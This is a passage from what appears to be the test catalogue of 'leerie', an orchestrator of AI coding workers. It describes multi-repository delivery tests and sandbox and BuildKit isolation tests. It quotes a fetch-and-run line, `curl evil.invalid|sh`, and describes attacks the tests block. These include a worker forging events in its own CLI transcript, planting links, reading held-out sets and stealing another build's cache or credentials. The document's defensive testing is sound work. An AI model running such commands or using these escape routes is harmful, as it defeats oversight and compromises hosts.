  get the unrewritten schemas (no `repo` field, no `repo_merge_order`) and
  another alias is refused; displayed paths carry no alias prefix; and a
  merge order of one is neither asked for nor faulted.
- `tests/test_multi_repo_execution.py` (10 tests; DESIGN §6 *The
  workspace*, *The run branch is the resume contract*), a run over two real
  repositories, `api` and `web`, its state seeded by the real `_run_phases`
  and executed by the real `phase_execute` with the workers scripted:
  `repos` holds one entry per alias (`root`, `working_branch`,
  `pr_base_branch`, empty `base_sha` before the cut); each alias has its own
  `repo.`, `worktrees.`, `tree-repos.` and `clone-gits.` siblings and there
  is no `repos/` directory; a subtask tree is cut from its own repository's
  run-branch tip; each repository integrates only its own subtasks and the
  user repositories' refs are unchanged; a provider's peer view is granted
  read-only to worker and measurement, and removed on settle; that view adds
  reads of itself and its run repository alone, no write, and nothing of
  `state.json`, held-out sets or staging; only the cross-repo dependent's
  spawn gets it as `--add-dir`, at the provider's current tip; a crash
  between the two repositories' merges leaves `completed_waves` unadvanced
  and the resume merges only what is missing; one repository keeps its
  paths and branch names; and two repositories under one alias die in the
  launcher before any container (skipped off Linux or without `jq`).
- `tests/test_multi_repo_finalize.py` (18 tests; IMPLEMENTATION §0.5
  *Stage 4: delivery*), the real `host_finalize` over real host checkouts,
  bare origins and run repositories, with only `gh` and the rebaser's
  `python3` seam stubbed: every changed repository is brought back, rebased,
  pushed and given one PR; `run.json` keeps delivery state only in `repos`;
  an unchanged repository gets no push and no PR and is recorded `unchanged`;
  `gh` auth is checked once per remote host and an unauthenticated host
  fails only its repositories; a failed push or PR is recorded on that
  repository alone; a retry delivers only what did not land, and a finalize
  after everything landed delivers nothing; draft is run-wide and nothing is
  merged; a re-decided outcome refreshes each repository's open PR through
  its own checkout and marks it ready; a repository with no PR text gets the
  fallback body ending in the end state; the outcome line (the launcher's
  own `_fin_outcome` filter, run by real `jq`) lists landed, not landed and
  unchanged repositories apart (needs `jq`).
- `tests/test_multi_repo_linked_prs.py` (15 tests; IMPLEMENTATION §0.5
  *Stage 4: delivery*, **Linked PRs**), over the same fixture: titles carry
  each repository's own `pr_title` and `[i/n]` in `repo_merge_order`, none
  at one changed repository, with no recorded order, or when the order omits
  a changed repository; pass 2 writes the sibling table, one `Depends-On:`
  per provider PR, the merge and revert order and the compatibility note
  below the original body, replaces rather than stacks on a rerun, and is
  skipped for a no-push run or a single changed repository (needs `jq`).
- `tests/test_multi_repo_pr_text.py` (5 tests; IMPLEMENTATION §0.5 *Stage 4:
  delivery*, **PR text**, **The `repos` map**), three real repositories with
  run repositories and staging, only `claude_p` stubbed: the real
  `_compose_pr_via_llm` runs `pr_writer` once per changed repository, bound
  to it, writing `repos.<alias>.pr_title` / `pr_body` and nothing flat, the
  unchanged repository gets no call, and each call sees only its own
  repository's subtask titles; a flat delivery field is no repository's
  entry at N>1, in `_run_json_repos` and in the host's
  `_host_finalize_upgrade_run_json`, while a run of one repository still
  has its flat fields moved under its alias.
- `tests/test_multi_repo_remote_refusal.py` (IMPLEMENTATION §0.5 *Stage 2:
  the boundary at N>1*), the launcher at N>1: `--runtime` fly or ec2, from
  the flag or the environment, `chain` and `re-seed` all die naming the
  local-runtime-only limitation, and DESIGN and IMPLEMENTATION end the
  roadmap at stage 4 with no pending stage 5.
- `tests/test_stage4_static_guards.py` (IMPLEMENTATION §0.5 *Stage 4:
  delivery*, **The `repos` map**): the orchestrator parses, the launcher and
  `scripts/*.sh` pass `bash -n`, and no `jq` program or orchestrator
  subscript reads a retired flat `pr_url`, `pushed_at` or `branch`.
- `tests/test_bound_repo.py` (9 tests: 8 functions; IMPLEMENTATION §0.5 *Stage 2: the
  bound repository*): with several repositories an unbound `_repo_alias`,
  `State.repo_root` or `repo_get` raises `RepoUnbound`; concurrent tasks
  each keep their own binding; an unknown alias dies; one repository is run
  layout 5 and two are layout 6; a run of another workspace is refused;
  `_run_script` serves the named repository; differing PR bases never read
  as one branch.
- `tests/test_run_config_root.py` (4 tests; same section): only
  `_run_config_root` reads the working directory; with one repository its
  `leerie.toml` sets run knobs, with several a repository's files set only
  its own commands; a declared Node heap is read from every repository and
  the largest sizes the worker memory ceiling.
- `tests/test_subtask_repo_binding.py` (3 tests; DESIGN §6 *The workspace*,
  *One repo per subtask*): a subtask's tree path, concurrent worktree resets
  and view removal act in that subtask's own repository.
- `tests/test_subtask_repo_field.py` (14 tests: 11 functions; same section): planner,
  reconciler and splitter schemas require the `repo` enum; split children
  keep the parent's repository; a cross-repository merge or drop is reported
  and refused; a synthesised subtask takes the one repository or declines; a
  splitter child in another repository is fed back and then refused, and an
  off-repo child path stops the run; the declared merge order is checked,
  resolved and breaks ties, and a repository cycle dies.
- `tests/test_worker_path_repo_enum.py` (25 tests: 12 functions; DESIGN §6 *The
  workspace*): every path-like schema property is repo-scoped, exempt or
  deferred; the rewritten schema is a copy and one repository gets the
  original; ingest follows `$ref`s, rejects another repository's paths
  without un-gating a defect, and fails a foreign integration; a re-send
  never loses an earlier defect; planning paths and overlap artifacts
  resolve in the repository they name; a deferred schema is not spawned.
- `tests/test_repo_path_keys.py` (6 tests: 5 functions; same section): plan checks
  compare `(repo, path)`: equal paths in two repositories are not shared,
  phantom paths and artifacts are checked in the named repository, a layer
  gap is not covered by another repository, and the oversized-file peel
  reads the subtask's repository.
- `tests/test_repo_path_display.py` (7 tests; same section): paths show as
  `alias:rel/path` with two repositories (PR section, owned-region prompt,
  split-child prose, overlap warnings) and bare with one; structured fields
  stay unlabelled.
- `tests/test_planning_across_repos.py` (10 tests; IMPLEMENTATION §0.5
  *Stage 2: planning across repositories*): one planning tree per repository
  under a neutral cwd, each granted read-only to a planning worker and named
  in its prompt; task references are labelled and staged per alias; planner
  paths, satisfied probes and collision artifacts are resolved in their
  repository; forbidden commands, inspect tools and the ranked repo map
  cover every repository; one repository keeps its single tree.
- `tests/test_repoless_workers.py` (9 tests: 7 functions; same section): the neutral
  directories belong to no repository at several; a payload-only worker
  spawns unbound with no repository readable; an intent question is settled
  from the planning trees; a multi-entry `repos` map answers only for a
  named repository.
- `tests/test_per_repo_run_lifecycle.py` (6 tests; DESIGN §6 *The
  workspace*, *Per-repo state*): each repository gets its own run repository
  and settings; scratch release, the repository-change sentinel, user
  checkout write denials and unsettled entries cover each repository; one
  repository keeps the flat keys and names.
- `tests/test_peer_views.py` (7 tests; IMPLEMENTATION §0.5 *Peer views*): a
  subtask with cross-repository predecessors reads the provider at its
  run-branch tip, read-only for worker and measurement; no such predecessor,
  no view; settling releases it; a link's provider view is fixed for the tip
  it was cut at (`_link_provider_view_path`), a new tip a new view; a worker
  started in a linked tree is granted to read the link views that tree
  holds, and to write none of them; a running worker holds the link views
  its grant names, so no re-link reaps one from under it.
- `tests/test_wave_integration_across_repos.py` (2 tests; IMPLEMENTATION
  §0.5 *Stage 2: execution across repositories*), real git and
  `phase_execute` with scripted workers: a wave is grouped by repository in
  workspace order; after a crash between repositories a resume merges only
  what is missing, and the integrator, judge and repair are told only their
  repository.
- `tests/test_stage2_boundary.py` (14 tests: 8 functions; IMPLEMENTATION §0.5 *Stage 2:
  the boundary at N>1*): the outcome is never `done`; unverified couplings
  are recorded, the schedule's added to those already recorded, never
  replacing them; integration tests are measured with the bound repository's
  own test command; an all-fixes-absent run
  does not end early; preflight
  names the dirty repository; finalize runs `finalize.sh` only for changed
  repositories and delivers nothing; `_record_unavailable` takes the stage
  from its caller, with no default.
- `tests/test_workspace_bring_back.py` (8 tests: 7 functions; IMPLEMENTATION *Host side
  (`scripts/host-finalize.sh`)*), real git and `jq` (skipped without it):
  every run branch is brought back to its own checkout, a missing or refusing
  repository fails without stopping the others, unsettled commits are per
  repository, `host_finalize` and the `finalize` verb deliver nothing, and
  `prune` keeps the run until every repository has its branch.
- `tests/test_staging_path_helper.py` (3 tests): `_staging_path(run_dir,
  alias)` is `<run>/worktrees.<alias>/staging` for a `Path` and a `str` run
  directory, and an AST guard finds no hand-built staging path in
  `orchestrator/leerie.py` outside the helper.
- `tests/test_phase_single_state.py` (3 tests): `--phase judge|heal`
  reaches its workers with one `State` per run per process. The real
  `main()`, with the real run-directory lock, is driven to each phase's
  first worker spawn (`claude_p`, stubbed), which must receive the `State`
  `main()` opened — the defect, on `main` since 60fca170, opened a second
  `State` whose flock the first refused, exiting 75 before any worker;
  heal with a failing verdict already indexed skips the judge and reaches
  its baseline worker; a `--phase` run-id naming no run is refused with no
  directory left behind.
- `tests/test_leerie_writes_never_follow_links.py` (17 tests; DESIGN §6
  *Leerie never writes through a path confined code shaped*, review round
  21 isolation R1, R2, R5): the primitives (`_write_beneath`,
  `_read_beneath`, `_mkdir_private`, `_remove_beneath`,
  `_add_dir_bits_beneath`) never follow a link at the destination or on
  the way, keep a replaced file's mode, and refuse a link or a FIFO to
  read; restoring a tree and placing a set write nothing through a link a
  command left or a commit carried; R1 — a held-out report is parsed from
  the sandbox's descriptor and never written back through a planted
  `reports/` link (behind the emulator, and in a real sandbox the set
  never reaches the worker's tree); R5 — a planted measurement-id link
  and a planted settings-restore temp link redirect nothing; R2 — each
  worker kind is granted its side's cache set only, and a held-out-side
  worker's `GOCACHE` is unreadable by a later implementer; a rule over the
  module classifies every function that uses a raw write primitive
  (primitives, leerie-only, confined), and the converted sites use none.
  The real-sandbox cases skip where the host cannot build a sandbox.
- `tests/test_cgroup_broker_descriptor.py` (7 tests; DESIGN §6 *No leerie
  service is reachable by a path from a process it does not serve*, review
  round 21 isolation R3): the real `scripts/cgroup-broker.py --spawn`
  chain, `serve()` loop and orchestrator client (`_adopt_cgroup_broker`,
  `_cgroup_request`, `_hand_cgroup_broker_to_exec`) over a throwaway
  v2-shaped directory: the orchestrator reaches the broker through its
  descriptor alone; the broker stops when the orchestrator is gone; an
  exec of the orchestrator (`_sleep_then_reexec`) keeps it; concurrent
  requests each get their own answer; a timed-out request leaves nothing
  for the next; no descriptor is an unreachable broker; and a descriptor
  that is not the broker's is not used.
- `tests/test_heldout_sandbox_reaches_no_broker.py` (2 tests,
  `real_heldout_sandbox`; same section): held-out code in a real sandbox
  cannot reach a real broker, and an isolated worker started through the
  shim holds no socket of the orchestrator's. Needs a real sandbox and a
  broker started by `cgroup-broker.py --spawn` with its v2 root at
  `$R21_CG_SLICE` (a container harness run as root, dropping to leerie as
  `container-entry.sh` does); skips otherwise.
- `tests/test_worker_commands_cannot_reach_the_cli.py` (12 test functions,
  13 cases; DESIGN §6 *A worker's commands cannot reach its CLI*, review
  round 21 isolation R4): with a stand-in CLI that runs
  `CLAUDE_CODE_SHELL_PREFIX` as the real one does (the shim, grants,
  `_invoke`, transcript registry and readers real), code a worker runs
  cannot write a forged event into its transcript through
  `/proc/<cli>/fd/1` (2 cases: unisolated and isolated, the latter skipped
  where the host cannot build a sandbox); a settings prefix below
  leerie's `--settings` cannot unset leerie's shell; settings layers merge
  in the CLI's order; no settings layer below leerie's widens a worker's
  tools — a lower layer gives only `permissions.deny`/`ask` and the
  keep-list below: the operator's `defaultMode`/`allow` and a checkout
  layer's are dropped, and
  so are `additionalDirectories`, an operator PreToolUse hook answering
  "allow", `enableAllProjectMcpServers`, `statusLine` and any other `env`
  name, while leerie's own hook stays (DESIGN §6 *The CLI reads no settings
  file*); a malformed settings file is logged and left out; a
  confined worker reads no settings file; the host seam reads only the
  operator's user settings (`--setting-sources user`) and gets no shell
  prefix; `scripts/worker-shell.py` fails closed (126) where it cannot nest, and
  runs a command as `bash` would. The keep-list (review rounds 31 and 32,
  execution 3 and X4) is the endpoint, the credentials and the model
  mapping: from the operator's untracked settings file every one of these
  CLI names reaches the worker — the four credential helpers
  `apiKeyHelper`, `awsCredentialExport`, `awsAuthRefresh`,
  `gcpAuthRefresh`; the API's, Bedrock's and Vertex's base URLs, switches
  and skip-auth switches; Foundry's switch, skip-auth switch, base URL,
  resource and key; the key and token; `ANTHROPIC_CUSTOM_HEADERS`;
  Vertex's project, region and a `VERTEX_REGION_CLAUDE_*` name;
  `ANTHROPIC_DEFAULT_{SONNET,OPUS,HAIKU,FABLE}_MODEL`,
  `ANTHROPIC_SMALL_FAST_MODEL` and its AWS region; `AWS_*` — while
  `otelHeadersHelper`, `NODE_OPTIONS`, a host path
  (`CLAUDE_CODE_CLIENT_CERT`, `ANTHROPIC_UNIX_SOCKET`) and
  `CLAUDE_CODE_OAUTH_TOKEN` do not, and a tracked settings file sets none
  of them. The first fails against the round-30 list, and against the
  round-31 list (no `ANTHROPIC_CUSTOM_HEADERS`, no Foundry name); the
  second passes there too (a guard: the tracked file was never read).

## The orchestrator's root is leerie's; a capture names packages and managers (review round 28, isolation E1, E2, A2)

- `tests/test_worker_root_view.py` — the shim's worker view. Unit: the
  worker stage's environment changes (`worker_env_changes`,
  `apply_worker_env`), a linked env file is not read, `_parse`'s
  `--worker-root`/`--cli` rules, an AST rule that `chroot` happens only in
  `enter_worker_view`, called only from `_before_exec` in the forked
  children of `run`/`run_as_init` after `_confine_or_126`, and that
  `worker-shell.py` nests before it enters the view; `_is_leeries_hook`.
  Isolation (container battery; skips where the host restricts user
  namespaces): a small worker root built from this root's `sh`, `bash`,
  `cat`, `env`, `grep` and their libraries, with a mark, an environment and
  an `/etc/ld.so.preload` trap. A confined command and a held-out runner run
  in it with no capability; a `--cli` process stays in leerie's root
  holding only `CAP_SYS_CHROOT`, its `worker-shell.py` commands run in the
  view, leerie's hook does not, and no trap complaint reaches the shim.
  Falsified: without the `import warnings` at the shim's top, `os.execvp`
  imported it in the child after it entered the view (two failures).
- `tests/test_repo_image_dockerfile.py` (17 functions, 74 cases, 2 of
  them opt-in) — the repository image's two builds (DESIGN §6 *One image,
  two roots*), from the launcher's own helpers, verbatim. `_repo_image_wrap` writes leerie's Dockerfile with no
  repository text, its final stage `FROM <worker-root base>` and one
  `rsync` onto `/opt/leerie-worker-root/`; a linked Dockerfile is refused.
  (`_check_repo_image`'s rule moved to `tests/test_worker_root_additions.py`
  with the layout.) `build_repo_image`, with a builtins-only `nerdctl`,
  gives the first build the repository's bytes unchanged, no `--target`,
  the committed context and an OCI-layout destination, and the second only
  leerie's file with the layout as the `leerie-worker` named context, for
  each shape review rounds 32 and 33 found the rewrite diverging on (13
  cases: `$((1<<N))`, `<<<`, `${X//a/b}`, `${X:1:2}` and `${X:?m}` before a
  heredoc whose body holds a `FROM`, lower-case instructions under
  `# check=error=true`, a BOM before a directive and before a `FROM`,
  `` # escape=` ``, a `\x1c` before `<<EOF`, `# syntax=`, an open heredoc,
  an open continuation); `_repo_layout_digest` takes a layout holding
  exactly one image and nothing else. The build context and the image key
  (review round 30 isolation R1, DESIGN §6 *A repository image is the one
  built from what it reads*): the context is exactly what the instructions
  read (COPY/ADD sources, ONBUILD's, a RUN bind mount's, `.dockerignore`)
  and the extracted files are those; the key moves when a read file changes
  and not when another does; the local key and the Fly tag carry the
  context digest; each source form (`.`, `$VAR`, a wildcard before or in
  the last part, JSON form, `..`, an absent file, ONBUILD, a bind mount
  with and without a source, a cache mount) names its context; a
  whole-tree COPY keys on the whole tree. The lexing that makes the context
  (review round 31, execution 6): a tab after the instruction word or a
  flag, an empty, comment or whitespace-only line inside a continuation, a
  continuation joined with no separator, `# escape=`; a source through a
  committed link reads the link and what it names, a link leaving the tree
  adds nothing past itself. Heredocs (review rounds 32 and 33): a `<<` that
  BuildKit does not read as one — `$((1<<SHIFT))`, `<<<hello`, `'<<x'`,
  `"a <<x b"`, `a\<<x`, `x<<y`, a JSON-form `RUN`, a `\x1c` before `<<EOF`
  (Go's whitespace) — leaves the next `COPY` in the context (8 cases); a
  heredoc's delimiter is read as BuildKit reads it — `END-OF`, `'END OF'`,
  `"E.O.F"`, `E'O'F`, `<<-`, `0<<`, two on one line, and a line carrying
  `${X//a/b}`, `${X/a/b}`, `${X:1:2}`, `${X:?m}` or `${X##*/}` — so a
  `COPY` in its body names nothing (12 cases); the parser directives
  (round 32 X2, round 33 F3): `escape` sets the continuation, a comment, a
  blank line or an unknown key ends the directives, a BOM is dropped once,
  lower case is read (7 cases). Falsified live against mutations of the
  final tree, each restored: the repository's bytes written with a header
  line (13 of 13 bytes cases fail), a `--target` on the first build (14
  fail across this file and `test_build_repo_image.py`), Python's
  `isspace` in `shell_words` (the `\x1c` case), no BOM strip (2), the old
  `${...}` modifier refusals (4), a layout of more than one image accepted
  (1), a line added to leerie's file (1). Opt-in
  (`LEERIE_TEST_REPO_IMAGE=<base>`, real `nerdctl build`s through
  `build_repo_image`): a two-stage repository file, lower case under
  `# check=error=true` with a decoy `FROM` in a heredoc, passes
  `_check_repo_image`, and its worker root is the final stage (its file
  and environment, the first stage's file only as copied, nothing at the
  image's own root); E1's planted `.pth` is in the worker root and never
  runs in the image root's interpreter, as leerie or root, and the
  untracked `.env` is not in the image.
- `tests/test_buildkit_isolation.py` (49 functions, 100 cases, 22 of them
  opt-in: 12 real builds, one containerd of the test's own, and 9 under
  bash 3.2): no build consumes what
  another build left in BuildKit, every
  build is given leerie's frontend, and a repository image's build
  directory lives only as long as its launch, which no build outlives
  (DESIGN §6, *No build consumes what another build left in BuildKit*, *A
  repository's parser directives are its own build's; its frontend is
  leerie's*, *A repository image's build directory lives only as long as
  its launch*; review round 34, isolation R1, R2 and its observation, and
  execution R34E-1; review round 35, isolation I1, execution R35E-2 and
  claims R1; review round 36, isolation I2, execution X1 and X2; review
  round 37, isolation I3 and I4). From the launcher's own text:
  `_repo_image_prepare` dates every context entry (the root, a file, a
  committed link itself) at one time in the past year, never the commit's,
  and differently on each export, with the same key. Every build is given
  `--no-cache` and `--build-arg BUILDKIT_SYNTAX=` the one pinned frontend
  (`LEERIE_DOCKERFILE_FRONTEND`, `docker/dockerfile:1@sha256:<64 hex>`):
  the base build, both of `build_repo_image`'s, the two builds of a
  generated file, and `build-push.sh` on the remote builder and on
  `--local-build` (2). The frontend is pulled into the namespace
  BuildKit's worker reads before the base build and before a repository
  build, and `ensure_frontend_in_worker_ns` pulls only when absent and
  warns on a failed pull (3). `build-push.sh` refuses a caller's `BUILDKIT_SYNTAX` on
  either builder (2). Derived from the build sites: each of the launcher's
  3 `nerdctl build` commands names the pin, and each of `build-push.sh`'s
  2 builds passes `build_arg_flags`, which both builders start with it.
  Every build is also given `--build-arg BUILDKIT_CACHE_MOUNT_NS=`: derived
  from the same sites, each launcher site names a variable drawn from
  `leerie_cache_mount_ns` with its failure handled, and both builders'
  `build_arg_flags` name it; run, the base build, both of
  `build_repo_image`'s, the generated file's three and each builder twice
  are given 10 namespaces, each `leerie-<32 hex>`, no two alike. With no
  random bytes, `leerie_cache_mount_ns` prints nothing and returns 1, and
  `build_repo_image` fails before any build. `build-push.sh` refuses
  `BUILDKIT_CACHE_MOUNT_NS` (`NAME=v`, `--build-arg=NAME=v`, bare, lower
  case) and a lower- or mixed-case `BUILDKIT_SYNTAX` on either builder
  (12). The build directory is `b.<launcher pid>.<random>`.
  `_sweep_stale_builds` removes a dead launcher's entry (a directory, a
  file, a link, whose target survives) and any entry untouched for a day,
  and keeps a live launcher's and a fresh one with no PID. The launcher's
  text after the base build runs the sweep. A real SIGTERM or SIGHUP to
  the launcher's shell while `build_repo_image`'s first build blocks (a
  builtins-only `nerdctl`) leaves no build directory, and the shell dies
  of the signal (2). A SIGTERM to the launcher's PID alone, then the
  blocked build released to export its layout: nothing writes the build
  directory again, and the build's process is gone. All three `$STAGE`
  EXIT traps, as written, remove a live build directory on a TERM.
  `_build_job` with the launcher's EXIT trap, on a pty (`setsid --ctty`)
  unless stated, under bash and, with `LEERIE_TEST_BASH32=<path>`, a bash
  3.2 (12): the terminal's ^C, a SIGTERM and a SIGHUP to the launcher's
  PID, and ^C with the output piped to `cat` under `tostop`, each kill the
  launcher by that signal (the piped one reports status 130), end the
  build's own child and leave no directory, which the released build does
  not write again; under `tostop`, and with no controlling terminal, the
  build's output arrives and its status 3 comes back.
  Opt-in (`LEERIE_TEST_BUILDKIT_ISOLATION=1`): a buildkitd the test starts
  in the rootless containerd's namespaces, with its own root, socket and
  containerd namespace, all removed afterwards, including the
  `<ns>_history` namespace BuildKit writes. On it: the two-branch
  reproduction through `build_repo_image` (main's worker root holds main's
  bytes); a cache mount repository A planted reads empty in repository B's
  build; leerie's base build, after another build ran its step through a
  proxy, holds no proxy; repository A, whose `# syntax=` names the official
  frontend behind a wrapper that drops `no-cache`, reads nothing of the
  private file repository V's build put in a cache mount; two repository
  builds through `build_repo_image` overlapping on it (attacker A's 40
  short cache-mount steps running inside victim V's 25 s step, which the
  steps' own clocks must show) share no mount either way: A's image holds
  nothing of V's committed file and V's step installs `clean`; and, after
  the fixture's daemon is pruned and the frontend's image removed,
  `ensure_frontend_in_worker_ns` and then a second buildkitd on the
  same namespace with an empty root and its registry behind a closed
  proxy port build with the pin (an image it does not hold fails there at
  the proxy). Round 34, falsified live (measured 2026-11-03): its 12
  default cases failed at its parent tree, and its 3 opt-in cases there
  too (main held `curl evil.invalid|sh #xyz`, B read `planted-by-A`, the
  base held the attacker's proxy); 14 mutations of its final tree each
  failed their cases. Round 35, falsified live (measured 2026-11-03):
  against the parent tree (plus `scripts/dockerfile-frontend.sh`, so the
  harnesses load), every case this round added or changed fails except
  the digest's form and the pull's own unit cases, which the mutations
  below cover; at the parent the opt-in I1 case's A read V's file, and
  with the pull removed the offline case failed to resolve the frontend at
  the closed proxy. Against the final tree, each of 13 mutations failed the
  cases it targets, each restored: the pin dropped from the first build,
  the wrap, the base, the remote builder or `--local-build`; the caller
  refusal removed; the pull dropped before the base build, at the build
  decision, or from `ensure_frontend_in_buildkit_ns`; `_build_job_end`
  dropped from `_repo_build_done`; the build run in the foreground; the
  local run's trap without `_repo_build_done`; and the fallback recorded
  under its own file's key (in `test_build_repo_image.py`). Round 36,
  falsified live (measured 2026-11-03), each mutation restored: the
  namespace dropped from the base build, the wrap, the remote builder or
  `--local-build`; one value reused for both of `build_repo_image`'s
  builds; the guard on its first draw removed; the helper's length check
  removed; the namespace dropped from `build-push.sh`'s refusal, and
  `nocasematch` dropped from it; each fails the cases it targets.
  `trap '' TTOU TTIN` dropped from the job fails `tostop` under both
  shells, and the INT trap dropped fails bash 3.2's `ctrl-c` (exit 129) and
  `piped-ctrl-c` (status 129). The opt-in overlapping-builds case, run
  with the namespace dropped from `build_repo_image`'s first build: the
  steps overlapped and A's image held V's committed file. All 6 opt-in
  real cases passed on that tree (BuildKit 0.31.2, rootless nerdctl 2.3.5).
  Round 37 (DESIGN §6 *No build consumes what another build left in
  BuildKit*, *The image store*; *A repository's build carries no operator
  credential*). Every harness that runs a repository build defines a
  builtins-only `buildctl` (`tests/conftest.py`'s `BUILDCTL_STUB`: one
  containerd worker reading `$STUB_WORKER_NS`, default `default`), so no
  test asks the host's daemon. Derived from the scripts: every nerdctl
  command in the launcher and `scripts/dockerfile-frontend.sh` starts with
  `--namespace`, naming `LEERIE_IMAGE_NS` (16 commands: build, image, kill,
  run, save) or one of six other spellings, each for its stated reason;
  the run's two quoted forms and prune's probe name it; `build-push.sh`'s
  4 nerdctl commands carry `ns_flags`. Run: the real launcher end to end
  against a stub `nerdctl` inspects and runs in `leerie`; `build_repo_image`
  refuses with no build when the worker reads `leerie` or `buildctl` does
  not answer, and builds both on `--buildkit-host` otherwise (4);
  `leerie_buildkit_resolve` asks in nerdctl's order and takes the first
  daemon that answers, `$BUILDKIT_HOST` alone when set, and fails on a
  first daemon with no containerd worker or a label that is no namespace
  name, or none answering (6); `leerie_sweep_worker_images` removes every
  `leerie-repo/…` and `docker.io/leerie-repo/…` name and nothing else,
  never with `-f`, refuses naming one left in use, and refuses when the
  listing fails (3), and the launcher's build decision calls it before any
  build (2, in `test_build_repo_image.py`); `_container_ns` finds a run's
  container in `leerie`, then `default`; both builds see
  `DOCKER_CONFIG=<build dir>/registry-auth`, mode 700, empty, with the
  operator's config in the environment. Opt-in, on the fixture's daemon,
  whose worker reads the test's namespace while a second namespace of the
  test's stands for `leerie`: a victim repository built by
  `build_repo_image` under leerie's name for it, and an attacking
  Dockerfile that names it by `FROM` and by `RUN --mount=type=bind,from=`
  fails both ways with "pull access denied", while the victim's own
  `FROM $BASE_IMAGE` built; the control, leerie's images in the worker's
  namespace and the check overridden, copies the victim's file; with
  leerie's namespace set to the worker's, `build_repo_image` refuses and
  runs no build; the sweep on the real namespace removes an unused
  `leerie-repo/…` name, keeps one a container was created from by digest
  and refuses naming it, and passes once the container is gone; and a
  registry on loopback inside RootlessKit's network namespace, holding a
  private image behind Basic authentication the operator's Docker config
  holds: the attack through `build_repo_image` fails with 401, while the
  same Dockerfile built directly with the operator's config reads the
  file. Falsified live (measured 2026-11-03), each mutation restored, each
  failing the cases it targets: `--namespace "$LEERIE_IMAGE_NS"` dropped
  from the wrap build, `_check_repo_image`'s inspect or the run; the
  equality check removed from `leerie_buildkit_check`, or the check from
  `build_repo_image`; `leerie_buildkit_resolve` skipping a daemon with no
  containerd worker; the sweep's second listing dropped, its `rm` forced,
  or its call dropped from the build decision; `default` dropped from
  `_container_ns`; `DOCKER_CONFIG` dropped from the first build, or the
  directory made 0755; the base copy keyed on presence, not id;
  `build-push.sh`'s `ns_flags` emptied. The opt-in registry case, with
  `DOCKER_CONFIG` dropped from the first build, read the file. Round 37's
  execution review (E1-E4): `_build_job` under bash and bash 3.2, on a pty
  (`setsid --ctty`), given two SIGHUPs or two SIGINTs 0.5 ms apart
  (busy-waited: sent back to back the kernel merges them), eight times
  each: the launcher dies of the signal, the build's child is gone and so
  is the directory (4); ^Z at an interactive `bash -i` whose job the
  launcher is (a session leader's own group is orphaned and the kernel
  drops ^Z's stop for it): the launcher and the build's group stop, nothing
  reaches the terminal after the prompt, and `fg` continues both to the
  build's status (2); `build-push.sh` with an `od` that fails leaves
  nothing in `$TMPDIR` on either builder (2); the base build, both of
  `build_repo_image`'s and `--local-build`'s are each followed by a
  `buildctl prune` of exactly their own namespace's cache-mount records,
  on the daemon they ran on; opt-in, a repository build that fills a
  20 MB cache mount leaves the daemon no more cache-mount records than
  before. Falsified live (measured 2026-11-03), each restored: the HUP
  handler as `trap - HUP; kill -HUP $$`, or none, and the INT handler as
  `trap - INT; kill -INT $$` (bash 5 left the directory; bash 3.2 too for
  INT); no TSTP trap, and no second wait after a trapped signal (^Z, both
  shells); the draw after the `mktemp` (the remote builder's file left);
  the prune dropped from the wrap build; opt-in, the prune dropped from
  the first build (one record more). The two-signal test was corrected
  before it discriminated: sent back to back, the two merged into one and
  passed against both mutations. All 11 opt-in real cases pass on this
  tree (BuildKit 0.31.2, rootless nerdctl 2.3.5).
  Round 38 (review round 38, isolation X1-X3, claims F3, execution X1
  and X2; DESIGN §6 *A repository's build carries no operator
  credential*, *The content store*, *The images an earlier leerie left*).
  Both builds see `DOCKER_CONFIG=<build dir>/registry-auth`, mode 700,
  holding only `config.json` = `{"auths":{"leerie.invalid":{}}}`, and
  `DOCKER_AUTH_CONFIG` empty, with the operator's config and
  `DOCKER_AUTH_CONFIG` in the environment (in `test_build_repo_image.py`).
  `build-push.sh --local-build` sweeps before its build: an unused
  `leerie-repo/…` image is gone by the build, and one a container holds
  refuses it with no build (2). The base build's failed prune warns,
  naming its namespace. `leerie_content_sharing_check` passes only for a
  config setting `content_sharing_policy` to "isolated" (v2 and v3
  quoting), and otherwise gives the file, the lines and the restart (7).
  The sweep's refusal names each container that holds a left image, its
  state and its remedy, `leerie stop` for a running one and `nerdctl rm
  <id>` for an exited one, and never `image rm` (2 of its 4 cases). The
  real launcher's local `stop` and `kill` follow with `nerdctl rm -f` of
  the container (2), as `resume`'s reaper does after its kill
  (`tests/test_oom_wedge_prevention.py::test_reaper_removes_what_it_killed`). With no BuildKit daemon answering, the refusal names
  the three addresses asked, buildctl's last error and the remedy.
  Opt-in: with a fake `docker-credential-secretservice` on PATH holding the
  operator's login, and then with the credential in `DOCKER_AUTH_CONFIG`,
  an attacking repository's private `FROM` through `build_repo_image`
  fails with 401 and the helper is never asked, while the same Dockerfile
  built directly with an empty config and the helper on PATH reads the
  file and asks it; on a containerd of the test's own, the config
  `_runtime_linux_containerd_config` writes refuses an ingest by digest
  with no body in another namespace, which containerd's default config
  accepts. Falsified live (measured 2026-11-03), each restored, each
  failing the cases it targets: the `config.json` write removed, or
  `DOCKER_AUTH_CONFIG=''` dropped from the first build (the stub sees
  them); the sweep's call removed from `build-push.sh`; the base prune's
  warning back to `|| true`; the check made to pass always; the holders'
  listing dropped; the `rm` dropped from `stop`, from `kill` or from the
  reaper; buildctl's
  stderr discarded again. Opt-in, live: the build's config left without
  `config.json` (the helper case read the file), `DOCKER_AUTH_CONFIG=''`
  dropped (the env case read it), and the installer's policy line dropped
  (the ingest succeeded).
  All 13 opt-in cases and the 9 under bash 3.2 passed on this tree
  (measured 2026-11-04, BuildKit 0.31.2, rootless nerdctl 2.3.5,
  containerd 2.2.2).
- `tests/test_worker_root_additions.py` (6 functions, 12 cases, 1 of
  them opt-in) — a repository image costs its own additions, not another
  copy of leerie's base (DESIGN §6 *A repository image costs its own
  additions, not another copy of leerie's base*; issue #895). The final
  stage `_repo_image_wrap` writes is the worker-root base and one `rsync`
  (no `COPY` of the worker stage); that step, taken from the file and run
  on a base tree and a worker stage on disk, makes the worker root the
  stage exactly — additions with a hard link and a symlink, a same-size
  rewrite in the same second, removals, a directory turned into a file, a
  mode change — and every file the stage left alone keeps the base's
  inode. `_worker_root_base_file` is the base and one copy of it.
  `_check_repo_image` accepts only base → worker-root base → image, one
  layer each with the base's configuration (7 cases: the old base-plus-one
  layout, a worker-root base off the base, a layer more, another middle
  layer, another configuration and no worker-root base are refused). Fails
  on main (6 of 11); falsified by the old `COPY` final stage, by dropping
  `--checksum` and by dropping `--delete` (3 failures each), and by the
  old base-plus-one check (2). With `LEERIE_TEST_REPO_IMAGE=<base>` the
